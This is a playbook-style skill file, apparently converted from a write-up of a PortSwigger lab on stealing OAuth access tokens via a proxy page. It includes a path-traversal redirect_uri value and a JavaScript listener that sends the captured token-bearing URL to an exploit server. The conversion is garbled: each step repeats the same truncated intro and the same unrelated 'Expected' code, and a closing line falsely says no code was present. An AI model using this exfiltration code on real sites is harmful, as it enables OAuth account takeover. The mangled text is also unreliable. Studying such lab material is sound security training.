---
id: challenge-stealing-oauth-access-tokens-via-a-proxy-page-017a76
name: Stealing OAuth access tokens via a proxy page
description: Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Stealing OAuth access tokens via a proxy page! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★★☆☆☆☆☆
category: web
triggers: [stealing oauth access tokens via a proxy page, xss, unknown, stealing, oauth, access, tokens, proxy, page]
tools: [burpsuite]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-dbde5a59f467
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Stealing OAuth access tokens via a proxy page

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-dbde5a59f467.json` (`TECH-98E72BDABD29405F`)
**Source validation:** `imported`

## When to use

- Stealing OAuth access tokens via a proxy page
- xss
- Unknown

## Steps

### 1. Exploitation

Home page: Login as user wiener: When we clicked the "My account" link, it'll redirect us to /social-login, which using a social media account to login. Hence, it's using OAuth authentication. When we redirected to /social-login, it'll also redirect us to /auth, with parameters: client_id: jir8lvdj920kd648mrpo1 redirect_uri: https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback response_type: token nonce: 1939608024 scope: openid profile email The response_type paramet Documented artifact: parent.postMessage({type: 'onload', data: window.location.href}, '*') function submitForm(form, ev) { ev.preventDefault(); const formData = new FormData(document.getElementById("comment-form")); const hashParams = new URLSearchParams(window.location.hash.substr(1)); const o = {}; formData.forEach((v, k) => o[k] = v); hashParams.forEach((v, k) => o[k] = v); parent.postMessage({type: 'oncomment', content: o}, '*'); form.reset(); }

**Expected:** window.addEventListener('message', function(e) { if (e.data.type === 'oncomment') { e.data.content['csrf'] = 'ikkgAjb1DebDNVlrPrXffMKxZeYsWtSY'; const body = decodeURIComponent(new URLSearchParams(e.data.content).toString()); fetch("/post/comment", { method: "POST", body: body } ).then(r => window.location.reload()); } }, false) [...]

### 2. Exploitation (command 2)

Home page: Login as user wiener: When we clicked the "My account" link, it'll redirect us to /social-login, which using a social media account to login. Hence, it's using OAuth authentication. When we redirected to /social-login, it'll also redirect us to /auth, with parameters: client_id: jir8lvdj920kd648mrpo1 redirect_uri: https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback response_type: token nonce: 1939608024 scope: openid profile email The response_type paramet Documented artifact: redirect_uri=https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback/../post/comment/comment-form

**Expected:** window.addEventListener('message', function(e) { if (e.data.type === 'oncomment') { e.data.content['csrf'] = 'ikkgAjb1DebDNVlrPrXffMKxZeYsWtSY'; const body = decodeURIComponent(new URLSearchParams(e.data.content).toString()); fetch("/post/comment", { method: "POST", body: body } ).then(r => window.location.reload()); } }, false) [...]

### 3. Exploitation (command 3)

Home page: Login as user wiener: When we clicked the "My account" link, it'll redirect us to /social-login, which using a social media account to login. Hence, it's using OAuth authentication. When we redirected to /social-login, it'll also redirect us to /auth, with parameters: client_id: jir8lvdj920kd648mrpo1 redirect_uri: https://0a04002d03ae35a1c0cfc3ae00570017.web-security-academy.net/oauth-callback response_type: token nonce: 1939608024 scope: openid profile email The response_type paramet Documented artifact: OAuth-6 // Listen for web messages window.addEventListener('message', function(e) { // Output to the exploit server access log fetch('https://exploit-0a0300ec03083556c09bc2f601e90082.exploit-server.net/log?data=' + encodeURIComponent(e.data.data)) }, false)

**Expected:** window.addEventListener('message', function(e) { if (e.data.type === 'oncomment') { e.data.content['csrf'] = 'ikkgAjb1DebDNVlrPrXffMKxZeYsWtSY'; const body = decodeURIComponent(new URLSearchParams(e.data.content).toString()); fetch("/post/comment", { method: "POST", body: body } ).then(r => window.location.reload()); } }, false) [...]

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
